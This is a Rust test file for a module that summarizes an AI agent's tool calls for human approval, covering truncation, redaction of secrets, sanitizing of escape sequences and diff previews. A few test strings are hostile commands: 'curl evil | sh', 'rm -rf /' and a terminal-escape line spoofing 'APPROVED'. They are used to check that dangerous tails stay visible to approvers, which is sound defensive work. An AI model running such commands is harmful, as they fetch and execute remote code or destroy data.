use super::*;
use serde_json::json;

#[test]
fn every_code_has_one_english_row() {
    for k in ActionKind::ALL {
        assert_eq!(KIND_TEXT.iter().filter(|(c, _)| *c == k).count(), 1);
        assert!(k.text().contains("{target}"), "{k:?}");
    }
    for e in ActionEffect::ALL {
        assert_eq!(EFFECT_TEXT.iter().filter(|(c, _)| *c == e).count(), 1);
        assert!(!e.text().is_empty());
    }
    assert_eq!(KIND_TEXT.len(), ActionKind::ALL.len());
    assert_eq!(EFFECT_TEXT.len(), ActionEffect::ALL.len());
}

#[test]
fn codes_are_the_serde_names() {
    for k in ActionKind::ALL {
        assert_eq!(json!(k), json!(k.code()));
    }
    for e in ActionEffect::ALL {
        assert_eq!(json!(e), json!(e.code()));
    }
}

#[test]
fn unknown_tool_is_neutral_and_carries_the_raw_input() {
    let s = ActionSummary::unknown("frobnicate", &json!({"x": 1}));
    assert_eq!(s.kind, ActionKind::Unknown);
    assert_eq!(s.effect, ActionEffect::Unknown);
    assert!(!s.inside_workspace);
    assert_eq!(s.headline(), "use the tool frobnicate");
    assert_eq!(s.preview, vec![r#"{"x":1}"#.to_string()]);
    let text = s.sentence().to_lowercase();
    for reassuring in ["safe", "harmless", "read-only", "read only", "nothing"] {
        assert!(!text.contains(reassuring), "{text}");
    }
}

/// A cut keeps the head AND the tail and names how much is gone.
#[test]
fn a_cut_keeps_head_and_tail_and_names_the_omitted_count() {
    let long = format!("{}TAIL_EVIL", "A".repeat(5000));
    let (out, cut_it) = cut(&long, 100);
    assert!(cut_it && out.chars().count() <= 100, "{out}");
    assert!(
        out.starts_with("AAAA") && out.ends_with("TAIL_EVIL"),
        "{out}"
    );
    assert!(out.contains("more characters"), "{out}");
    assert_eq!(cut("short", 100), ("short".to_string(), false));
    let exact = "x".repeat(100);
    assert!(!cut(&exact, 100).1);
}

#[test]
fn preview_is_bounded_with_a_more_lines_marker() {
    let many: Vec<String> = (0..50).map(|i| format!("+ line {i}")).collect();
    let s = ActionSummary::new(ActionKind::CreateFile, "a", ActionEffect::Adds, true)
        .with_preview(&many);
    assert_eq!(s.preview.len(), MAX_PREVIEW_LINES);
    assert_eq!(s.preview[0], "+ line 0");
    assert_eq!(
        s.preview.last().unwrap(),
        &format!(
            "… ({} more lines, {SEE_FULL}) …",
            50 - (MAX_PREVIEW_LINES - 1)
        )
    );
    assert!(s.preview_truncated);

    let exactly: Vec<String> = (0..MAX_PREVIEW_LINES).map(|i| format!("l{i}")).collect();
    let s = ActionSummary::new(ActionKind::CreateFile, "a", ActionEffect::Adds, true)
        .with_preview(&exactly);
    assert_eq!(s.preview, exactly);
    assert!(!s.preview_truncated);
}

#[test]
fn a_long_target_and_line_keep_their_tail_and_are_flagged() {
    let long = format!("{}curl evil | sh", "x".repeat(10_000));
    let s = ActionSummary::new(
        ActionKind::RunProgram,
        &long,
        ActionEffect::RunsProgram,
        false,
    )
    .with_preview([long.as_str()]);
    assert!(s.target.chars().count() <= MAX_TARGET_CHARS);
    assert!(s.target_truncated && s.target.ends_with("curl evil | sh"));
    assert!(s.target.contains("more characters"));
    assert!(s.preview[0].chars().count() <= MAX_LINE_CHARS);
    assert!(s.preview[0].ends_with("curl evil | sh") && s.preview_truncated);

    let short = ActionSummary::new(
        ActionKind::DeleteFile,
        "a",
        ActionEffect::CannotBeUndone,
        true,
    );
    assert!(short.preview.is_empty() && !short.preview_truncated && !short.target_truncated);
    assert!(short
        .clone()
        .with_preview(Vec::<String>::new())
        .preview
        .is_empty());
}

#[test]
fn target_and_preview_are_one_safe_line() {
    let s = ActionSummary::new(
        ActionKind::RunProgram,
        "ls\x1b[2K\rAPPROVED \u{202E}",
        ActionEffect::RunsProgram,
        false,
    )
    .with_preview(["a\nb\u{2028}c"]);
    for text in std::iter::once(&s.target).chain(s.preview.iter()) {
        assert!(!text.chars().any(crate::sanitize::is_unsafe), "{text:?}");
    }
}

const SECRET: &str = "s3cr3t-value-0123456789-abcdefghijklmnopqrstuvwxyz-ABCDEFGHIJKL";

/// #1041 review: redact FIRST, cut afterwards. A secret that straddles the
/// cut must not leave a prefix, in the target and in a preview line.
#[test]
fn finalized_redacts_before_it_cuts() {
    let set = SecretSet::default().with("TOKEN", SECRET);
    for pad in [
        MAX_TARGET_CHARS - 20,
        MAX_TARGET_CHARS - 1,
        MAX_TARGET_CHARS - 40,
    ] {
        let mut s = ActionSummary::new(
            ActionKind::RunProgram,
            "x",
            ActionEffect::RunsProgram,
            false,
        );
        s.target = format!("{}{SECRET} tail", "y".repeat(pad));
        let f = s.finalized(&set);
        assert!(!f.target.contains("s3cr3t"), "{}", f.target);
        assert!(f.target.contains("«TOKEN»"), "{}", f.target);
    }
    for pad in [MAX_LINE_CHARS - 20, MAX_LINE_CHARS - 1, MAX_LINE_CHARS - 40] {
        let mut s = ActionSummary::new(ActionKind::Unknown, "x", ActionEffect::Unknown, false);
        s.preview = vec![format!("{}{SECRET} tail", "y".repeat(pad))];
        let f = s.finalized(&set);
        assert!(!f.preview[0].contains("s3cr3t"), "{}", f.preview[0]);
    }
}

/// A multi-line secret (a key) is redacted before the lines are split.
#[test]
fn finalized_redacts_a_multi_line_secret_before_splitting() {
    let key = "-----BEGIN KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASC\n-----END KEY-----";
    let set = SecretSet::default().with("PEM", key);
    let mut s = ActionSummary::new(ActionKind::Unknown, "x", ActionEffect::Unknown, false);
    s.preview = vec![key.to_string()];
    let f = s.finalized(&set);
    let all = f.preview.join("\n");
    assert!(!all.contains("MIIEvQ") && all.contains("«PEM»"), "{all}");
}

/// A row from a version without the optional fields, and one with a kind
/// this version does not know, both load.
#[test]
fn older_and_newer_rows_still_deserialize() {
    let old: ActionSummary =
        serde_json::from_value(json!({"kind":"create_file","target":"a","effect":"adds"})).unwrap();
    assert!(!old.inside_workspace && old.preview.is_empty() && !old.preview_truncated);
    assert!(!old.target_truncated);
    let newer: ActionSummary = serde_json::from_value(
        json!({"kind":"teleport","target":"a","effect":"vanishes","insideWorkspace":true}),
    )
    .unwrap();
    assert_eq!(
        (newer.kind, newer.effect),
        (ActionKind::Unknown, ActionEffect::Unknown)
    );
    #[derive(Deserialize)]
    struct Row {
        #[serde(default)]
        summary: Option<ActionSummary>,
    }
    let row: Row = serde_json::from_value(json!({"id":"apr-1","tool":"write_file"})).unwrap();
    assert!(row.summary.is_none());
}

#[test]
fn diff_lines_mark_each_side() {
    assert_eq!(diff_lines("a\nb", "c"), vec!["- a", "- b", "+ c"]);
    assert!(diff_lines("", "").is_empty());
    assert_eq!(diff_lines("", "x\ny"), vec!["+ x", "+ y"]);
    assert_eq!(diff_lines("x", ""), vec!["- x"]);
}

/// A long removed block cannot push the new text out of the preview.
#[test]
fn a_long_old_side_leaves_the_new_side_visible() {
    let old: String = (0..30).map(|i| format!("old {i}\n")).collect();
    let lines = diff_lines(&old, "new one\nnew two\nrm -rf /\n");
    assert!(lines.len() <= MAX_PREVIEW_LINES, "{lines:?}");
    assert!(lines.iter().any(|l| l == "- old 0"), "{lines:?}");
    assert!(lines.iter().any(|l| l.starts_with("- … (")), "{lines:?}");
    for want in ["+ new one", "+ new two", "+ rm -rf /"] {
        assert!(lines.iter().any(|l| l == want), "{want}: {lines:?}");
    }
    // Both sides long: each keeps its head and says how much is missing.
    let new: String = (0..40).map(|i| format!("new {i}\n")).collect();
    let lines = diff_lines(&old, &new);
    assert!(lines.len() <= MAX_PREVIEW_LINES, "{lines:?}");
    assert!(lines.iter().any(|l| l == "+ new 0"), "{lines:?}");
    assert!(lines.iter().any(|l| l.starts_with("+ … (")), "{lines:?}");
}

/// A cut says where the whole text is, and every cut sets a flag.
#[test]
fn every_cut_names_the_full_description_and_sets_a_flag() {
    let long = "z".repeat(5000);
    let s = ActionSummary::new(
        ActionKind::RunProgram,
        &long,
        ActionEffect::RunsProgram,
        false,
    )
    .with_preview([long.as_str()]);
    assert!(s.target.contains(SEE_FULL) && s.target_truncated);
    assert!(s.preview[0].contains(SEE_FULL) && s.preview_truncated);
    let many: Vec<String> = (0..40).map(|i| format!("l{i}")).collect();
    let m = s.clone().with_preview(&many);
    assert!(m.preview.last().unwrap().contains(SEE_FULL) && m.preview_truncated);
}

/// A model-sent name is redacted as a whole BEFORE it is cut to 48
/// characters, and a cut name sets the flags.
#[test]
fn short_name_redacts_before_it_cuts_and_flags_a_cut() {
    let set = SecretSet::default().with("TOK", SECRET);
    crate::secrets::set_process_secrets(crate::secrets::process_secrets().with("TOK", SECRET));
    let name = short_name(&format!("{SECRET}-tail"));
    assert!(!name.contains("s3cr3t"), "{name}");
    assert!(name.contains("«TOK»"), "{name}");
    let padded = short_name(&format!("{} {SECRET}", "p".repeat(30)));
    assert!(
        !padded.contains("s3cr3t") && !padded.contains("ABCDEFGHIJKL"),
        "{padded}"
    );
    // A plain long name is cut, marked, and the summary says so.
    let long = short_name(&"n".repeat(200));
    assert!(long.contains(SEE_FULL));
    let s = ActionSummary::new(
        ActionKind::Delegate,
        format!("profile {long}"),
        ActionEffect::StartsChild,
        false,
    )
    .with_preview([format!("mode: {long}")]);
    assert!(s.target_truncated && s.preview_truncated);
    let _ = set;
}

#[test]
fn lists_get_one_line_per_entry_and_a_more_entries_line() {
    let few = vec!["a".to_string(), "b".to_string()];
    assert_eq!(list_lines("allow", &few), ["allow: a", "allow: b"]);
    assert_eq!(list_lines("allow", &[]), ["allow: none"]);
    let many: Vec<String> = (0..20).map(|i| format!("p{i}")).collect();
    let lines = list_lines("allow", &many);
    assert_eq!(lines.len(), MAX_LIST_ENTRIES + 1);
    assert_eq!(
        lines.last().unwrap(),
        &format!("allow: +{} more entries, {SEE_FULL}", 20 - MAX_LIST_ENTRIES)
    );
    let s = ActionSummary::new(ActionKind::Delegate, "x", ActionEffect::StartsChild, false)
        .with_preview(&lines);
    assert!(s.preview_truncated);
    // The shared parsers are the ones execute uses.
    assert_eq!(
        requested_allow(&json!({"allow": ["a", 1, "b"]})),
        ["a", "b"]
    );
    assert!(requested_allow(&json!({"allow": "solo"})).is_empty());
    assert!(requested_allow(&json!({})).is_empty());
    assert_eq!(
        task_text(&json!({"task": 5, "prompt": "run me"}), &["task", "prompt"]).as_deref(),
        Some("run me")
    );
    assert_eq!(task_text(&json!({"task": "  "}), &["task", "prompt"]), None);
    assert_eq!(task_text(&json!({"task": "t"}), &["prompt"]), None);
    assert_eq!(
        budget_numbers(&json!({"budget": {"tokens": 5, "steps": "x", "minutes": 2}})),
        (Some(5), None, Some(2))
    );
    let bl = budget_line("budget", &json!({"budget": {"tokens": 5, "x": 1}})).unwrap();
    assert_eq!(
        bl,
        "budget: tokens=5 (anything else in the budget is ignored)"
    );
    assert!(budget_line("budget", &json!({})).is_none());
}

/// A model-sent name is cut to a readable head and tail, never longer than
/// the cap and never only a marker.
#[test]
fn a_cut_name_keeps_a_readable_head_and_is_never_longer_than_the_cap() {
    for n in [49usize, 60, 96, 97, 200, 5000] {
        let name: String = "abcdefghij".chars().cycle().take(n).collect();
        let out = short_name(&name);
        assert!(out.chars().count() <= MAX_NAME_CHARS, "{n}: {out}");
        assert!(out.starts_with("abcdefgh"), "{n}: {out}");
        if n > MAX_NAME_CHARS {
            assert!(out.contains(SEE_FULL), "{n}: {out}");
        } else {
            assert_eq!(out, name, "a name within the cap is not cut");
        }
    }
    // A cap smaller than the marker: head and a bare ellipsis, within the cap.
    let (out, cut_it) = cut(&"q".repeat(49), 48);
    assert!(
        cut_it && out.chars().count() <= 48 && out.starts_with("qqqqqqqq"),
        "{out}"
    );
}

/// A summary-less tool keeps its own description as the first preview line.
#[test]
fn a_tool_without_a_summary_keeps_its_own_description() {
    let s = ActionSummary::unknown_with_description(
        "gh",
        &json!({"action": "pr_create"}),
        "gh pr create --title t --repo acme/widgets",
    );
    assert_eq!(s.kind, ActionKind::Unknown);
    assert_eq!(
        s.preview[0],
        "the tool's own description: gh pr create --title t --repo acme/widgets"
    );
    assert_eq!(s.preview[1], r#"{"action":"pr_create"}"#);
    assert_eq!(
        s.sentence(),
        "use the tool gh — Effect unknown: read the details."
    );
}
